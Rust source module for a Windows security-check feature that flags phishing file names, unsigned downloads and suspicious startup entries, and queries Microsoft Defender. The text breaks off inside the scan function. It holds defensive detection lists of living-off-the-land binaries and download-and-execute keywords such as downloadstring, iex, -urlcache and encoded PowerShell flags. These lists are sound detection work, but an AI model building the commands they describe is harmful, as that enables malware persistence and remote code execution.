//! Security Check: warning signs, not an antivirus. Microsoft Defender does the
//! malware detection (we ask it for its status and threat history, and to scan);
//! Windows checks digital signatures; this module adds the well-known red flags
//! of phishing files and of programs that start with Windows.
//! Nothing here deletes or changes anything.

use crate::fixes::run_ps;
use crate::rules::{self, Env};
use serde_json::{json, Value};
use std::collections::HashMap;
use std::io::Read;
use std::os::windows::process::CommandExt;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::atomic::{AtomicBool, Ordering};
use std::time::{Duration, UNIX_EPOCH};

pub const HIGH: &str = "high"; // looks like an attack
pub const MEDIUM: &str = "medium"; // worth a closer look
pub const LOW: &str = "low"; // minor, for information

fn rank(level: &str) -> u8 {
    match level {
        HIGH => 3,
        MEDIUM => 2,
        LOW => 1,
        _ => 0,
    }
}

#[derive(Clone, Debug, PartialEq)]
pub struct Flag {
    pub level: &'static str,
    pub title: String,
    pub detail: String,
}

fn flag(level: &'static str, title: impl Into<String>, detail: impl Into<String>) -> Flag {
    Flag { level, title: title.into(), detail: detail.into() }
}

fn top_level(flags: &[Flag]) -> &'static str {
    flags.iter().max_by_key(|f| rank(f.level)).map(|f| f.level).unwrap_or("ok")
}

fn flags_json(flags: &[Flag]) -> Value {
    let mut f: Vec<&Flag> = flags.iter().collect();
    f.sort_by_key(|x| std::cmp::Reverse(rank(x.level)));
    Value::Array(f.iter().map(|x| json!({"level": x.level, "title": x.title, "detail": x.detail})).collect())
}

/// Run a PowerShell script whose last output line is JSON.
fn ps_json(script: &str) -> Result<Value, String> {
    let full = format!("[Console]::OutputEncoding = [Text.Encoding]::UTF8\n$ProgressPreference = 'SilentlyContinue'\n{script}");
    let (rc, out) = run_ps(&full);
    let line = out.lines().rev().map(str::trim).find(|l| l.starts_with('{') || l.starts_with('['));
    match line {
        Some(l) => serde_json::from_str(l).map_err(|e| format!("Unreadable answer from PowerShell: {e}")),
        None if out.trim().is_empty() => Err(format!("PowerShell gave no answer (exit code {rc}).")),
        None => Err(out.trim().chars().take(400).collect()),
    }
}

// ================================================================ file types
/// Lower-case extension without the dot ("" if none).
fn ext_of(name: &str) -> String {
    rules::extension(name).trim_start_matches('.').to_string()
}

/// Files that run code when opened.
const RUNNABLE: &[&str] = &["exe", "com", "scr", "pif", "cpl", "msi", "msp", "bat", "cmd", "ps1", "vbs", "vbe", "js", "jse",
                            "wsf", "wsh", "hta", "lnk", "jar", "reg", "msc", "appref-ms"];
/// Scripts and script-like files that are rarely downloaded on purpose.
const SCRIPTS: &[&str] = &["js", "jse", "vbs", "vbe", "wsf", "wsh", "hta", "ps1", "bat", "cmd", "scr", "pif", "com", "cpl", "jar",
                           "reg", "msc"];
/// Scripts that are almost never legitimate as a download, even without a download mark.
const RARE_SCRIPTS: &[&str] = &["hta", "vbs", "vbe", "jse", "wsf", "wsh", "scr", "pif", "cpl"];
const PROGRAMS: &[&str] = &["exe", "msi", "msix", "msixbundle", "appx", "appxbundle"];
const DISK_IMAGES: &[&str] = &["iso", "img", "vhd", "vhdx"];
const MACRO_DOCS: &[&str] = &["docm", "dotm", "xlsm", "xltm", "xlam", "pptm", "potm", "ppam"];
/// What a fake "first" extension pretends to be.
const LOOKS_LIKE: &[&str] = &["pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "txt", "rtf", "odt", "csv", "jpg", "jpeg", "png",
                              "gif", "bmp", "mp3", "mp4", "mov", "avi", "wav", "zip", "rar", "7z", "html", "htm", "eml"];

fn kind_of(ext: &str) -> &'static str {
    match ext {
        "exe" | "com" | "pif" | "jar" | "appref-ms" => "program",
        "scr" => "screensaver program",
        "msi" | "msp" => "installer",
        "lnk" => "shortcut",
        "reg" => "registry file",
        "cpl" => "Control Panel program",
        "msc" => "management console file",
        _ => "script",
    }
}

const BIDI: &[char] = &['\u{202A}', '\u{202B}', '\u{202C}', '\u{202D}', '\u{202E}', '\u{2066}', '\u{2067}', '\u{2068}', '\u{2069}'];

/// Red flags in a file name alone: tricks that make a program look like a document.
pub fn name_flags(name: &str) -> Vec<Flag> {
    let mut out = vec![];
    let ext = ext_of(name);
    let runnable = RUNNABLE.contains(&ext.as_str());
    if name.chars().any(|c| BIDI.contains(&c)) {
        out.push(flag(HIGH, "Hidden text-direction character",
            format!("The name contains an invisible character that flips the text direction, a trick to make a {} look like a harmless file. Its real ending is .{ext}.", if runnable { kind_of(&ext) } else { "file" })));
    }
    if !runnable {
        return out;
    }
    let stem = &name[..name.len() - ext.len() - 1];
    // whitespace, plus the blank-looking Hangul filler and Braille blank used for the same trick
    let trimmed = stem.trim_end_matches(|c: char| c.is_whitespace() || c == '\u{3164}' || c == '\u{2800}');
    let padded = stem.chars().count() - trimmed.chars().count();
    let inner = ext_of(trimmed);
    if !inner.is_empty() && LOOKS_LIKE.contains(&inner.as_str()) {
        out.push(flag(HIGH, "Fake file type",
            format!("It looks like a .{inner} file, but it's really a {} (.{ext}) that runs when you open it. This is a classic phishing trick.", kind_of(&ext))));
    }
    if padded >= 3 || stem.contains("     ") {
        out.push(flag(HIGH, "File type pushed out of sight",
            format!("The name has a long run of spaces so the real ending (.{ext}) is cut off in Explorer and in emails.")));
    }
    out
}

// ================================================================ mark of the web
#[derive(Clone, Debug, Default, PartialEq)]
pub struct Motw {
    pub zone: u32,
    pub host: String,
    pub referrer: String,
}

impl Motw {
    pub fn from_internet(&self) -> bool {
        self.zone >= 3
    }
}

pub fn parse_zone(text: &str) -> Option<Motw> {
    let mut m = Motw::default();
    let mut any = false;
    for line in text.lines() {
        let Some((k, v)) = line.split_once('=') else { continue };
        let v = v.trim().to_string();
        match k.trim().to_ascii_lowercase().as_str() {
            "zoneid" => { m.zone = v.parse().unwrap_or(0); any = true; }
            "hosturl" => m.host = v,
            "referrerurl" => m.referrer = v,
            _ => {}
        }
    }
    any.then_some(m)
}

/// Windows marks downloaded files with a hidden Zone.Identifier stream.
pub fn mark_of_web(path: &str) -> Option<Motw> {
    let raw = std::fs::read(format!("{path}:Zone.Identifier")).ok()?;
    parse_zone(&rules::decode(&raw))
}

// ================================================================ signatures
#[derive(Clone, Debug, Default)]
pub struct Sig {
    pub status: String,
    pub signer: String,
}

/// Authenticode status for each path (keyed by lower-case path), from Windows' own check.
pub fn signatures(paths: &[String]) -> HashMap<String, Sig> {
    let mut out = HashMap::new();
    if paths.is_empty() {
        return out;
    }
    let list = std::env::temp_dir().join(format!("diskcleaner_sig_{}_{}.txt", std::process::id(),
        std::time::SystemTime::now().duration_since(UNIX_EPOCH).map(|d| d.as_nanos()).unwrap_or(0)));
    if std::fs::write(&list, paths.join("\n")).is_err() {
        return out;
    }
    let lp = list.to_string_lossy().replace('\'', "''");
    let script = format!(r#"$list = Get-Content -LiteralPath '{lp}' -Encoding UTF8
$out = @(foreach ($line in $list) {{ $p = [string]$line; if (-not $p) {{ continue }}
  try {{ $s = Get-AuthenticodeSignature -LiteralPath $p -ErrorAction Stop
    $n = ''; if ($s.SignerCertificate) {{ $n = $s.SignerCertificate.GetNameInfo([System.Security.Cryptography.X509Certificates.X509NameType]::SimpleName, $false) }}
    [ordered]@{{ p = $p; s = [string]$s.Status; n = [string]$n }} }}
  catch {{ [ordered]@{{ p = $p; s = 'Error'; n = '' }} }} }})
ConvertTo-Json -InputObject $out -Compress"#);
    if let Ok(Value::Array(items)) = ps_json(&script) {
        for it in items {
            let p = it["p"].as_str().unwrap_or("").to_lowercase();
            out.insert(p, Sig { status: it["s"].as_str().unwrap_or("").to_string(), signer: it["n"].as_str().unwrap_or("").to_string() });
        }
    }
    let _ = std::fs::remove_file(&list);
    out
}

fn sig_flags(sig: &Sig, downloaded: bool, what: &str) -> Vec<Flag> {
    match sig.status.as_str() {
        "HashMismatch" => vec![flag(HIGH, "Broken signature",
            format!("This {what} was changed after it was signed. That happens when a file is damaged or tampered with. Don't run it."))],
        "NotTrusted" | "UnknownError" => vec![flag(MEDIUM, "Signature isn't trusted",
            format!("This {what} is signed, but Windows doesn't trust the certificate. Signed malware often looks like this."))],
        "NotSigned" if downloaded => vec![flag(MEDIUM, "Not signed, downloaded from the internet",
            format!("Nothing says who made this {what}, and it came from the internet. Run it only if you know exactly where it came from."))],
        "NotSigned" => vec![flag(LOW, "Not signed",
            format!("Nothing says who made this {what}. Many small tools aren't signed, but most well-known apps are."))],
        _ => vec![],
    }
}

// ================================================================ files with red flags
#[derive(Clone, Copy, PartialEq, Debug)]
pub enum Place {
    Downloads,
    Desktop,
    Documents,
    Attachments,
}

impl Place {
    fn label(self) -> &'static str {
        match self {
            Place::Downloads => "Downloads",
            Place::Desktop => "Desktop",
            Place::Documents => "Documents",
            Place::Attachments => "Email attachments",
        }
    }
}

/// The red flags for one file. `shallow` is true for files at the top of the place
/// (or one folder down), where a downloaded or emailed file usually lands.
pub fn file_flags(name: &str, place: Place, shallow: bool, motw: Option<&Motw>, sig: Option<&Sig>) -> Vec<Flag> {
    let ext = ext_of(name);
    let e = ext.as_str();
    let web = motw.map_or(false, |m| m.from_internet());
    let attach = place == Place::Attachments;
    let mut out = name_flags(name);
    // "x.zip.js"-style names are normal inside code projects: a fake script type counts only near the top
    if !shallow && SCRIPTS.contains(&e) {
        out.retain(|f| f.title != "Fake file type");
    }
    if shallow && SCRIPTS.contains(&e) && (web || attach || RARE_SCRIPTS.contains(&e)) {
        out.push(flag(MEDIUM, if web { "Script downloaded from the internet" } else if attach { "Script in an email attachment" } else { "Script file" },
            format!("A {} (.{e}) runs with your rights as soon as it's opened. Phishing emails often send these as invoices or delivery notes. Don't open it unless you know exactly where it came from.", kind_of(e))));
    }
    if shallow && e == "lnk" && (place == Place::Downloads || attach || web) {
        out.push(flag(MEDIUM, "Downloaded shortcut",
            "A shortcut can start any command. Shortcuts that arrive by download or email, often inside a zip or disk image, are a common phishing trick."));
    }
    if shallow && MACRO_DOCS.contains(&e) && (web || attach) {
        out.push(flag(MEDIUM, "Office file with macros, from the internet",
            "This document can contain macros: code that runs if you click Enable Content. Only enable it if you trust the sender."));
    }
    if shallow && DISK_IMAGES.contains(&e) && (web || attach) {
        out.push(flag(LOW, "Disk image from the internet",
            "Usually fine (Windows and many apps come as disk images), but attackers also use them to get past download warnings. Be careful with any shortcut or script inside."));
    }
    if PROGRAMS.contains(&e) {
        if let Some(s) = sig {
            let what = if e == "exe" { "program" } else { "installer" };
            let f = sig_flags(s, web || attach, what);
            // Unsigned programs that weren't downloaded are only worth a note at the top of Downloads or Desktop.
            out.extend(f.into_iter().filter(|x| x.level != LOW || (shallow && place != Place::Documents)));
        }
    }
    out
}

fn known_places(env: &Env) -> Vec<(Place, String)> {
    let home = env.or("USERPROFILE", "");
    let local = env.or("LOCALAPPDATA", "");
    let mut out = vec![];
    let mut add = |p: Place, path: String| {
        if !path.is_empty() && Path::new(&path).is_dir() && !out.iter().any(|(_, x): &(Place, String)| rules::same_path(x, &path)) {
            out.push((p, path));
        }
    };
    if !home.is_empty() {
        add(Place::Downloads, rules::join(&home, "Downloads"));
        add(Place::Desktop, rules::join(&home, "Desktop"));
        add(Place::Documents, rules::join(&home, "Documents"));
    }
    for od in ["OneDrive", "OneDriveConsumer", "OneDriveCommercial"] {
        if let Some(o) = env.get(od) {
            add(Place::Desktop, rules::join(o, "Desktop"));
            add(Place::Documents, rules::join(o, "Documents"));
        }
    }
    if !local.is_empty() {
        add(Place::Attachments, rules::join(&local, r"Microsoft\Windows\INetCache\Content.Outlook"));
        add(Place::Attachments, rules::join(&local, r"Microsoft\Olk\Attachments"));
    }
    out
}

const SKIP_DIRS: &[&str] = &["node_modules", ".git", "target", "vendor", "__pycache__", ".venv", "venv", ".gradle", ".next", "bin",
                             "obj", "packages", ".cache", ".svn"];
const MAX_DEPTH: usize = 4;
const MAX_ENTRIES: usize = 60_000;

fn interesting(ext: &str) -> bool {
    RUNNABLE.contains(&ext) || PROGRAMS.contains(&ext) || DISK_IMAGES.contains(&ext) || MACRO_DOCS.contains(&ext)
}

struct Candidate {
    path: String,
    name: String,
    place: Place,
    shallow: bool,
    size: u64,
    mtime: u64,
    motw: Option<Motw>,
}

fn walk(dir: &Path, depth: usize, place: Place, seen: &mut usize, out: &mut Vec<Candidate>, cancel: &AtomicBool) {
    let Ok(rd) = std::fs::read_dir(dir) else { return };
    for e in rd.flatten() {
        if cancel.load(Ordering::Relaxed) || *seen >= MAX_ENTRIES {
            return;
        }
        *seen += 1;
        let Ok(md) = e.metadata() else { continue };
        let name = e.file_name().to_string_lossy().to_string();
        if md.is_dir() {
            let lower = name.to_lowercase();
            if rules::is_link(&md) || depth >= MAX_DEPTH || SKIP_DIRS.contains(&lower.as_str()) || lower.contains("node_modules") {
                continue;
            }
            walk(&e.path(), depth + 1, place, seen, out, cancel);
            continue;
        }
        let ext = ext_of(&name);
        if !interesting(&ext) && !name.chars().any(|c| BIDI.contains(&c)) {
            continue;
        }
        let path = e.path().to_string_lossy().to_string();
        let mtime = md.modified().ok().and_then(|t| t.duration_since(UNIX_EPOCH).ok()).map_or(0, |d| d.as_secs());
        let shallow = depth <= if place == Place::Attachments { 2 } else { 1 };
        out.push(Candidate { motw: mark_of_web(&path), path, name, place, shallow, size: md.len(), mtime });
    }
}

/// Files in Downloads, Desktop, Documents and email attachments that show warning signs.
pub fn check_files(cancel: &AtomicBool) -> Vec<Value> {
    let env = Env::system();
    let mut cands = vec![];
    for (place, root) in known_places(env) {
        let mut seen = 0;
        walk(Path::new(&root), 0, place, &mut seen, &mut cands, cancel);
    }
    // Signatures only for programs that could matter (downloaded ones, or near the top).
    let to_sign: Vec<String> = cands.iter()
        .filter(|c| PROGRAMS.contains(&ext_of(&c.name).as_str()) && (c.shallow || c.motw.as_ref().map_or(false, |m| m.from_internet())))
        .take(400).map(|c| c.path.clone()).collect();
    let sigs = if cancel.load(Ordering::Relaxed) { HashMap::new() } else { signatures(&to_sign) };
    let mut out: Vec<(u8, Value)> = vec![];
    for c in &cands {
        let sig = sigs.get(&c.path.to_lowercase());
        let flags = file_flags(&c.name, c.place, c.shallow, c.motw.as_ref(), sig);
        if flags.is_empty() {
            continue;
        }
        let lvl = top_level(&flags);
        let m = c.motw.clone().unwrap_or_default();
        out.push((rank(lvl), json!({"path": c.path, "name": c.name, "folder": rules::parent_dir(&c.path), "place": c.place.label(),
            "size": c.size, "mtime": c.mtime, "level": lvl, "flags": flags_json(&flags), "from": m.host, "referrer": m.referrer,
            "downloaded": m.from_internet(), "sigStatus": sig.map(|s| s.status.clone()).unwrap_or_default(),
            "signer": sig.map(|s| s.signer.clone()).unwrap_or_default()})));
    }
    out.sort_by(|a, b| b.0.cmp(&a.0).then(b.1["mtime"].as_u64().cmp(&a.1["mtime"].as_u64())));
    out.into_iter().map(|x| x.1).collect()
}

// ================================================================ startup programs
const LOLBINS: &[&str] = &["powershell.exe", "pwsh.exe", "cmd.exe", "wscript.exe", "cscript.exe", "mshta.exe", "rundll32.exe",
                           "regsvr32.exe", "certutil.exe", "bitsadmin.exe", "conhost.exe", "forfiles.exe"];
const WINDOWS_NAMES: &[&str] = &["svchost.exe", "csrss.exe", "lsass.exe", "winlogon.exe", "services.exe", "explorer.exe", "smss.exe",
                                 "dllhost.exe", "taskhostw.exe", "spoolsv.exe", "wininit.exe", "conhost.exe", "rundll32.exe",
                                 "ctfmon.exe", "sihost.exe"];

/// Split a startup command into the program it runs and its arguments.
pub fn split_command(cmd: &str) -> (String, String) {
    let c = cmd.trim();
    if let Some(rest) = c.strip_prefix('"') {
        return match rest.find('"') {
            Some(i) => (rest[..i].to_string(), rest[i + 1..].trim().to_string()),
            None => (rest.to_string(), String::new()),
        };
    }
    // Unquoted: the shortest run of words that ends in a program name or names a file that exists.
    let words: Vec<&str> = c.split(' ').collect();
    for i in 1..=words.len() {
        let cand = words[..i].join(" ");
        let lower = cand.to_lowercase();
        let ends_exe = [".exe", ".com", ".bat", ".cmd", ".lnk", ".vbs", ".js", ".ps1", ".scr"].iter().any(|x| lower.ends_with(x));
        if ends_exe || (i < words.len() && Path::new(&cand).is_file()) {
            return (cand, words[i..].join(" ").trim().to_string());
        }
    }
    (words.first().unwrap_or(&"").to_string(), words.get(1..).map(|w| w.join(" ")).unwrap_or_default())
}

/// Turn a program name or path into a full path, the way Windows would find it.
pub fn resolve_program(prog: &str, env: &Env) -> String {
    let p = env.expand(prog.trim().trim_matches('"'));
    if p.contains('\\') || p.contains('/') {
        return p;
    }
    let windir = env.or("SystemRoot", r"C:\Windows");
    let names = if ext_of(&p).is_empty() { vec![format!("{p}.exe"), p.clone()] } else { vec![p.clone()] };
    let mut dirs = vec![rules::join(&windir, "System32"), windir.clone(), rules::join(&windir, "SysWOW64")];
    dirs.extend(env.or("PATH", "").split(';').filter(|d| !d.is_empty()).map(String::from));
    for d in &dirs {
        for n in &names {
            let full = rules::join(d, n);
            if Path::new(&full).is_file() {
                return full;
            }
        }
    }
    p
}

fn in_dir(path: &str, dir: &str) -> bool {
    !dir.is_empty() && rules::inside(&rules::norm_win(path), &rules::norm_win(dir))
}

/// Red flags for a startup entry, before its signature is known.
pub fn startup_flags(program: &str, args: &str, exists: bool, env: &Env) -> Vec<Flag> {
    let mut out = vec![];
    let exe = rules::file_name(program).to_lowercase();
    let a = args.to_lowercase();
    let windir = env.or("SystemRoot", r"C:\Windows");
    if program.trim().is_empty() {
        return out;
    }
    if !exists {
        out.push(flag(LOW, "The program is missing",
            "It points to a file that no longer exists, so it does nothing. You can turn it off in Startup apps or Task Scheduler."));
        return out;
    }
    if WINDOWS_NAMES.contains(&exe.as_str()) && !in_dir(program, &windir) {
        out.push(flag(HIGH, "Pretends to be a Windows file",
            format!("{exe} is the name of a Windows system file, but this copy isn't in the Windows folder. Malware often uses Windows names to hide.")));
    }
    if LOLBINS.contains(&exe.as_str()) {
        let ps = exe == "powershell.exe" || exe == "pwsh.exe";
        let encoded = ps && a.split_whitespace().any(|w| ["-e", "-en", "-enc", "-enco", "-encodedcommand", "-ec"].contains(&w)
                                                         || (w.starts_with("-enc") && "-encodedcommand".starts_with(w)));
        let downloads = ["downloadstring", "downloadfile", "invoke-webrequest", "iwr ", "net.webclient", "frombase64string",
                         "invoke-expression", "iex ", "iex(", "-urlcache", "/transfer", "http://", "https://", "javascript:", "vbscript:", "scrobj"]
            .iter().any(|x| a.contains(x));
        let hidden = ps && (a.contains("-w hidden") || a.contains("-windowstyle hidden") || a.contains("-win hidden"));
        // rundll32 opening a web link (url.dll) is ordinary; rundll32 running javascript: is an attack
        if encoded || downloads && (exe != "rundll32.exe" || a.contains("javascript:")) {
            out.push(flag(HIGH, if encoded { "Hidden PowerShell command" } else { "Downloads or runs code from the web" },
                format!("At startup this runs {exe} with a command that's {} This is how a lot of malware stays on a PC.",
                    if encoded { "encoded so you can't read it." } else { "fetched from the internet or hidden in text." })));
        } else if exe == "rundll32.exe" && a.split(',').next().map_or(false, |dll| in_dir(&resolve_program(dll.trim().trim_matches('"'), env), &windir)) {
            // a Windows library run by Windows' own tool: normal
        } else if exe == "cmd.exe" && only_deletes(&a) {
            // e.g. OneDrive's "cmd /q /c del /q <old setup file>": a one-off cleanup, not a script
        } else if exe != "conhost.exe" || !a.is_empty() {
            out.push(flag(if hidden { HIGH } else { MEDIUM }, format!("Runs a script through {exe}"),
                format!("Windows' own {exe} starts something else here{}. Some apps do this, but malware does too. Make sure you recognise what it runs.",
                    if hidden { ", in a hidden window" } else { "" })));
        }
    }
    let temp = env.or("TEMP", "");
    let home = env.or("USERPROFILE", "");
    let odd = [temp.clone(), rules::join(&home, r"AppData\Local\Temp"), rules::join(&home, "Downloads"), r"C:\Users\Public".to_string(),
               format!("{}\\$Recycle.Bin", env.system_drive())];
    if odd.iter().any(|d| in_dir(program, d)) {
        out.push(flag(MEDIUM, "Runs from a temporary or download folder",
            "Installed apps live in Program Files or AppData. A program that starts with Windows from Temp, Downloads or Public is unusual."));
    } else {
        let parent = rules::norm_win(&rules::parent_dir(program));
        let pd = rules::norm_win(&env.or("ProgramData", r"C:\ProgramData"));
        let roaming = rules::norm_win(&env.or("APPDATA", ""));
        if parent == pd || (!roaming.is_empty() && parent == roaming) {
            out.push(flag(MEDIUM, "Runs from an unusual place",
                "The program sits loose at the top of ProgramData or AppData instead of in its own folder, which installed apps rarely do."));
        }
    }
    out
}

/// cmd.exe arguments that only delete files, with nothing chained after (no &, |, or redirection).
fn only_deletes(args: &str) -> bool {
    let words: Vec<&str> = args.split_whitespace().skip_while(|w| w.starts_with('/')).collect();
    matches!(words.first().copied(), Some("del" | "erase" | "rd" | "rmdir")) && !args.contains(['&', '|', '>', '<'])
}

fn startup_script() -> &'static str {
    r#"$out = New-Object System.Collections.ArrayList
$approved = @{}
foreach ($root in 'HKCU:', 'HKLM:') { foreach ($sub in 'Run', 'Run32', 'StartupFolder') {
  try { $p = Get-ItemProperty -LiteralPath "$root\Software\Microsoft\Windows\CurrentVersion\Explorer\StartupApproved\$sub" -ErrorAction Stop
    foreach ($v in $p.PSObject.Properties) { if ($v.Value -is [byte[]] -and $v.Value.Length -gt 0) { $approved["$root|$($v.Name)"] = [int]$v.Value[0] } } } catch {} } }
$skip = 'PSPath', 'PSParentPath', 'PSChildName', 'PSDrive', 'PSProvider'
$keys = @(
  @('HKCU:', 'Software\Microsoft\Windows\CurrentVersion\Run', 'Registry, your account'),
  @('HKCU:', 'Software\Microsoft\Windows\CurrentVersion\RunOnce', 'Registry, once, your account'),
  @('HKLM:', 'SOFTWARE\Microsoft\Windows\CurrentVersion\Run', 'Registry, all users'),
  @('HKLM:', 'SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce', 'Registry, once, all users'),
  @('HKLM:', 'SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Run', 'Registry, all users (32-bit)'),
  @('HKLM:', 'SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\RunOnce', 'Registry, once, all users (32-bit)'))
foreach ($k in $keys) { try { $p = Get-ItemProperty -LiteralPath "$($k[0])\$($k[1])" -ErrorAction Stop
  foreach ($v in $p.PSObject.Properties) { if ($skip -notcontains $v.Name) { $a = $approved["$($k[0])|$($v.Name)"]
    [void]$out.Add([ordered]@{ src = 'reg'; where = $k[2]; key = "$($k[0])\$($k[1])"; name = $v.Name; cmd = [string]$v.Value; off = ($null -ne $a -and ($a % 2) -eq 1) }) } } } catch {} }
$sh = New-Object -ComObject WScript.Shell
foreach ($f in @(@([Environment]::GetFolderPath('Startup'), 'Startup folder, your account', 'HKCU:'), @([Environment]::GetFolderPath('CommonStartup'), 'Startup folder, all users', 'HKLM:'))) {
  if ($f[0] -and (Test-Path -LiteralPath $f[0])) { foreach ($i in @(Get-ChildItem -LiteralPath $f[0] -File -Force -ErrorAction SilentlyContinue)) {
    if ($i.Name -eq 'desktop.ini') { continue }
    $cmd = '"' + $i.FullName + '"'
    if ($i.Extension -eq '.lnk') { try { $l = $sh.CreateShortcut($i.FullName); if ($l.TargetPath) { $cmd = ('"' + $l.TargetPath + '" ' + $l.Arguments).Trim() } } catch {} }
    $a = $approved["$($f[2])|$($i.Name)"]
    [void]$out.Add([ordered]@{ src = 'folder'; where = $f[1]; key = $i.FullName; name = $i.BaseName; cmd = $cmd; off = ($null -ne $a -and ($a % 2) -eq 1) }) } } }
try { foreach ($t in @(Get-ScheduledTask -ErrorAction Stop)) { if ($t.TaskPath -like '\Microsoft\*') { continue }
  foreach ($ac in @($t.Actions)) { if ($ac.Execute) {
    [void]$out.Add([ordered]@{ src = 'task'; where = 'Scheduled task'; key = $t.TaskPath + $t.TaskName; name = $t.TaskName; cmd = ('"' + $ac.Execute.Trim('"') + '" ' + $ac.Arguments).Trim(); off = ([string]$t.State -eq 'Disabled'); author = [string]$t.Author }) } } } } catch {}
ConvertTo-Json -InputObject @($out) -Compress"#
}

/// Everything that starts with Windows: Run keys, Startup folders and scheduled tasks (Microsoft's own tasks left out).
pub fn check_startup() -> Result<Vec<Value>, String> {
    let env = Env::system();
    let items = match ps_json(startup_script())? {
        Value::Array(a) => a,
        v @ Value::Object(_) => vec![v],
        _ => vec![],
    };
    struct Entry { item: Value, program: String, args: String, exists: bool }
    let entries: Vec<Entry> = items.into_iter().map(|it| {
        let (prog, args) = split_command(it["cmd"].as_str().unwrap_or(""));
        let program = resolve_program(&prog, env);
        let exists = !program.is_empty() && Path::new(&program).is_file();
        Entry { item: it, program, args: env.expand(&args), exists }
    }).collect();
    let mut to_sign: Vec<String> = entries.iter().filter(|e| e.exists).map(|e| e.program.clone()).collect();
    to_sign.sort_by_key(|p| p.to_lowercase());
    to_sign.dedup_by_key(|p| p.to_lowercase());
    let sigs = signatures(&to_sign);
    let mut out: Vec<(u8, Value)> = entries.into_iter().map(|e| {
        let mut flags = startup_flags(&e.program, &e.args, e.exists, env);
        let sig = sigs.get(&e.program.to_lowercase()).cloned().unwrap_or_default();
        if e.exists {
            flags.extend(sig_flags(&sig, false, "program").into_iter().map(|mut f| {
                if f.level == LOW { f.level = MEDIUM; } // unsigned and starting with Windows: worth a look
                f
            }));
        }
        let lvl = top_level(&flags);
        let it = &e.item;
        (rank(lvl), json!({"src": it["src"], "where": it["where"], "key": it["key"], "name": it["name"], "command": it["cmd"],
            "off": it["off"].as_bool().unwrap_or(false), "author": it["author"].as_str().unwrap_or(""),
            "path": e.program, "args": e.args, "exists": e.exists, "sigStatus": sig.status, "signer": sig.signer,
            "level": lvl, "flags": flags_json(&flags)}))
    }).collect();
    out.sort_by(|a, b| b.0.cmp(&a.0).then_with(|| a.1["name"].as_str().unwrap_or("").to_lowercase().cmp(&b.1["name"].as_str().unwrap_or("").to_lowercase())));
    Ok(out.into_iter().map(|x| x.1).collect())
}

// ================================================================ Microsoft Defender
pub fn mpcmdrun() -> Option<PathBuf> {
    let env = Env::system();
    let platform = Path::new(&env.or("ProgramData", r"C:\ProgramData")).join(r"Microsoft\Windows Defender\Platform");
    let mut best: Option<(Vec<u64>, PathBuf)> = None;
    if let Ok(rd) = std::fs::read_dir(&platform) {
        for e in rd.flatten() {
            let exe = e.path().join("MpCmdRun.exe");
            if !exe.is_file() {
                continue;
            }
            let ver: Vec<u64> = e.file_name().to_string_lossy().split(|c: char| !c.is_ascii_digit()).filter_map(|p| p.parse().ok()).collect();
            if best.as_ref().map_or(true, |(v, _)| ver > *v) {
                best = Some((ver, exe));
            }
        }
    }
    best.map(|b| b.1).or_else(|| {
        let p = Path::new(&env.or("ProgramFiles", r"C:\Program Files")).join(r"Windows Defender\MpCmdRun.exe");
        p.is_file().then_some(p)
    })
}

const STATUS_SCRIPT: &str = r#"function U($d) { if ($d -and $d.Year -gt 1601) { [int64]([DateTimeOffset]$d).ToUnixTimeSeconds() } else { $null } }
$r = [ordered]@{}
try { $s = Get-MpComputerStatus -ErrorAction Stop
  $r.status = [ordered]@{ service = [bool]$s.AMServiceEnabled; antivirus = [bool]$s.AntivirusEnabled; realtime = [bool]$s.RealTimeProtectionEnabled;
    tamper = [bool]$s.IsTamperProtected; sigUpdated = (U $s.AntivirusSignatureLastUpdated); quickScan = (U $s.QuickScanEndTime);
    fullScan = (U $s.FullScanEndTime); mode = [string]$s.AMRunningMode }
} catch { $r.statusError = $_.Exception.Message }
try { $names = @{}
  foreach ($t in @(Get-MpThreat -ErrorAction Stop)) { $names[[string]$t.ThreatID] = @{ name = [string]$t.ThreatName; severity = [int]$t.SeverityID } }
  $r.threats = @(foreach ($d in @(Get-MpThreatDetection -ErrorAction Stop)) { $n = $names[[string]$d.ThreatID]
    $nm = 'Unknown threat'; $sv = 0; if ($n) { $nm = $n.name; $sv = $n.severity }
    [ordered]@{ name = $nm; severity = $sv; status = [int]$d.ThreatStatusID; time = (U $d.InitialDetectionTime);
      resources = @(@($d.Resources) | ForEach-Object { [string]$_ }); process = [string]$d.ProcessName } })
} catch { $r.threatsError = $_.Exception.Message }
try { $r.av = @(Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct -ErrorAction Stop |
  ForEach-Object { [ordered]@{ name = [string]$_.displayName; state = [int64]$_.productState } }) } catch {}
ConvertTo-Json -InputObject $r -Depth 6 -Compress"#;

/// Defender's status, the threats it has found, and any other antivirus Windows knows about.
pub fn defender_status() -> Value {
    let mut v = ps_json(STATUS_SCRIPT).unwrap_or_else(|e| json!({"statusError": e}));
    v["scanner"] = json!(mpcmdrun().is_some());
    if let Some(av) = v.get_mut("av").and_then(|a| a.as_array_mut()) {
        for a in av.iter_mut() {
            let st = a["state"].as_i64().unwrap_or(0);
            a["on"] = json!((st >> 12) & 0xF == 1);
            a["defender"] = json!(a["name"].as_str().unwrap_or("").to_lowercase().contains("defender"));
        }
    }
    v
}

pub struct ScanOutcome {
    pub ok: bool,
    pub code: i32,
    pub threats: Vec<String>,
    pub output: String,
    pub cancelled: bool,
}

pub fn parse_scan_output(text: &str) -> Vec<String> {
    let mut out: Vec<String> = text.lines()
        .filter_map(|l| l.trim().strip_prefix("Threat").map(str::trim_start).and_then(|r| r.strip_prefix(':')).map(|s| s.trim().to_string()))
        .filter(|s| !s.is_empty())
        .collect();
    out.dedup();
    out
}

/// Ask Defender to scan one file or folder, or (target None) to run a quick scan.
/// Defender deals with anything it finds the way its settings say (usually quarantine).
pub fn defender_scan(target: Option<&str>, cancel: &AtomicBool) -> ScanOutcome {
    let fail = |msg: String| ScanOutcome { ok: false, code: -1, threats: vec![], output: msg, cancelled: false };
    let Some(exe) = mpcmdrun() else { return fail("Microsoft Defender's scanner (MpCmdRun.exe) isn't on this PC.".into()) };
    let mut cmd = Command::new(exe);
    cmd.creation_flags(0x0800_0000).stdout(Stdio::piped()).stderr(Stdio::piped()).stdin(Stdio::null());
    match target {
        None => { cmd.args(["-Scan", "-ScanType", "1"]); }
        Some(p) => {
